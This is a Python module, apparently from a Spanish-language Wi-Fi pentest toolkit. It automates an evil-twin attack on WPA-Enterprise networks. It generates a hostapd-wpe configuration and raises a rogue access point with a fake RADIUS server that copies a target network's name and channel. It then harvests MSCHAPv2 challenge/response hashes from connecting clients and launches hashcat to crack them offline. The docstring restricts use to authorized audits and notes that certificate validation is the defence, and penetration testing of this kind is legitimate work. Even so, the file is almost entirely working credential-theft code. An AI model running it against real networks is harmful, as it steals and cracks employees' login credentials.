#!/usr/bin/env python3
"""Auditoria WPA-Enterprise (EAP) con un RADIUS falso: hostapd-wpe.

En redes Enterprise no hay PSK que crackear: la autenticacion es 802.1X/EAP
contra un servidor RADIUS. Esta auditoria levanta un AP Enterprise con el
servidor RADIUS integrado de hostapd-wpe; cuando un cliente intenta asociarse
contra el, hostapd-wpe registra el challenge/response EAP (MSCHAPv2), que luego
se crackea offline con hashcat (-m 5500, NetNTLMv1) o asleap.

Captura credenciales de usuarios corporativos: usar SOLO en auditorias
autorizadas sobre infraestructura propia o con permiso explicito. La defensa
real del lado cliente es validar el certificado del servidor RADIUS.
"""

import re
from pathlib import Path

from utilitis.terminal import launchInTerminal
from utilitis.common import (
    RED, GREEN, YELLOW, GRAY, RESET,
    capturesPath, requireTools, runCommand,
)
from utilitis.eviltwin import _pickApIface, _preflight
from config.logEvent import logEvent

# Rutas habituales de los certificados por defecto de hostapd-wpe en Kali.
CERT_DIR_CANDIDATES = (
    Path("/etc/hostapd-wpe/certs"),
    Path("/usr/share/hostapd-wpe/certs"),
)
EAP_USER_CANDIDATES = (
    Path("/etc/hostapd-wpe/hostapd-wpe.eap_user"),
    Path("/usr/share/hostapd-wpe/hostapd-wpe.eap_user"),
)


def _findExisting(candidates):
    """Devuelve la primera ruta existente de la lista, o None."""
    return next((p for p in candidates if p.exists()), None)


def _writeWpeConfig(workDir, apIface, essid, channel, certDir, eapUser):
    """Genera el hostapd-wpe.conf apuntando a los certificados detectados.

    Args:
        workDir: Carpeta de trabajo.
        apIface: Interfaz del AP Enterprise.
        essid: ESSID a anunciar.
        channel: Canal.
        certDir: Directorio con ca.pem/server.pem/dh.
        eapUser: Ruta del fichero eap_user de hostapd-wpe.

    Returns:
        Path del fichero de configuracion generado.
    """
    conf = workDir / "hostapd-wpe.conf"
    conf.write_text(
        f"interface={apIface}\n"
        "driver=nl80211\n"
        f"ssid={essid}\n"
        "hw_mode=g\n"
        f"channel={channel}\n"
        "ieee8021x=1\n"
        "eap_server=1\n"
        f"eap_user_file={eapUser}\n"
        f"ca_cert={certDir}/ca.pem\n"
        f"server_cert={certDir}/server.pem\n"
        f"private_key={certDir}/server.pem\n"
        "private_key_passwd=whatever\n"
        f"dh_file={certDir}/dh\n"
        "wpa=2\n"
        "wpa_key_mgmt=WPA-EAP\n"
        "wpa_pairwise=CCMP\n"
    )
    return conf


def _extractHashcatHashes(logFile, outFile):
    """Extrae del log de hostapd-wpe las lineas de hash en formato hashcat.

    hostapd-wpe imprime 'hashcat NETNTLM: user::::response:challenge' por cada
    intento MSCHAPv2 capturado. Se vuelcan a outFile para crackear con -m 5500.

    Args:
        logFile: Ruta del log de hostapd-wpe.
        outFile: Fichero donde escribir los hashes extraidos.

    Returns:
        Numero de hashes extraidos.
    """
    try:
        text = Path(logFile).read_text(encoding="utf-8", errors="ignore")
    except Exception:
        return 0

    hashes = []
    for line in text.splitlines():
        match = re.search(r"hashcat NETNTLM:\s*(\S+)", line)
        if match:
            hashes.append(match.group(1))

    if not hashes:
        return 0
    Path(outFile).write_text("\n".join(hashes) + "\n", encoding="utf-8")
    return len(hashes)


def _crackEnterprise(logFile, workDir):
    """Ofrece crackear el challenge/response capturado (hashcat o asleap)."""
    hashFile = workDir / "enterprise_netntlm.txt"
    count = _extractHashcatHashes(logFile, hashFile)
    if count == 0:
        print(f"{YELLOW}[!] No se encontraron hashes MSCHAPv2 en {logFile}.{RESET}")
        print(f"{GRAY}    Ningun cliente completo la autenticacion EAP contra el AP falso.{RESET}")
        return

    print(f"{GREEN}[+] {count} hash(es) NetNTLM extraidos a {hashFile}{RESET}")
    if not requireTools("hashcat"):
        return
    wordlist = input("Ruta del diccionario [/usr/share/wordlists/rockyou.txt]: ").strip() \
        or "/usr/share/wordlists/rockyou.txt"
    if not Path(wordlist).exists():
        print(f"{RED}[!] El diccionario no existe.{RESET}")
        return
    launchInTerminal(
        "Enterprise: hashcat -m 5500",
        f"hashcat -m 5500 -a 0 '{hashFile}' '{wordlist}'",
        keepOpen=True,
    )
    print(f"{GRAY}[*] hashcat -m 5500 (NetNTLMv1) lanzado sobre {hashFile.name}.{RESET}")


def enterpriseAttack(target):
    """Levanta un AP Enterprise con hostapd-wpe y captura el EAP challenge/response.

    Args:
        target: Red objetivo seleccionada (dict con essid y ch). Se usa como
            valor por defecto del ESSID y canal del AP falso.
    """
    if not requireTools("hostapd-wpe"):
        return
    if not target:
        print(f"{RED}[!] Selecciona primero una red objetivo (Opción 4).{RESET}")
        return

    certDir = _findExisting(CERT_DIR_CANDIDATES)
    eapUser = _findExisting(EAP_USER_CANDIDATES)
    if not certDir or not eapUser:
        print(f"{RED}[!] No encuentro los certificados/eap_user de hostapd-wpe.{RESET}")
        print(f"{GRAY}    Esperaba algo en /etc/hostapd-wpe/. Instala el paquete o ajusta las rutas.{RESET}")
        return

    print(f"\n{YELLOW}[!] Auditoria Enterprise (hostapd-wpe): solo en redes autorizadas.{RESET}")
    print(f"{GRAY}    Captura challenge/response EAP de clientes que se asocien al AP falso.{RESET}")

    apIface = _pickApIface()
    if not apIface:
        return
    if not _preflight(apIface, None):
        return

    essid = input(f"ESSID del AP Enterprise [{target['essid']}]: ").strip() or target["essid"]
    channel = input(f"Canal [{target['ch']}]: ").strip() or target["ch"]

    workDir = capturesPath() / "enterprise"
    workDir.mkdir(parents=True, exist_ok=True)
    conf = _writeWpeConfig(workDir, apIface, essid, channel, certDir, eapUser)
    logFile = workDir / "hostapd-wpe.log"

    print(f"{GREEN}[+] Levantando AP Enterprise '{essid}' en canal {channel}...{RESET}")
    # Ejecutamos dentro de workDir para que el log quede junto a la captura.
    launchInTerminal(
        "Enterprise: hostapd-wpe",
        f"cd '{workDir}' && hostapd-wpe '{conf}' 2>&1 | tee '{logFile}'",
        keepOpen=True,
    )
    logEvent(f"AP Enterprise (hostapd-wpe) levantado: ssid={essid} iface={apIface}")

    print(f"\n{GRAY}[*] Esperando intentos de autenticacion. Log -> {logFile}{RESET}")
    input("Pulsa ENTER cuando quieras detener y crackear lo capturado...")

    runCommand(["pkill", "hostapd-wpe"], timeout=10, quiet=True)
    runCommand(["ip", "addr", "flush", "dev", apIface], timeout=10, quiet=True)

    _crackEnterprise(logFile, workDir)
    input("\nENTER para volver al menu...")
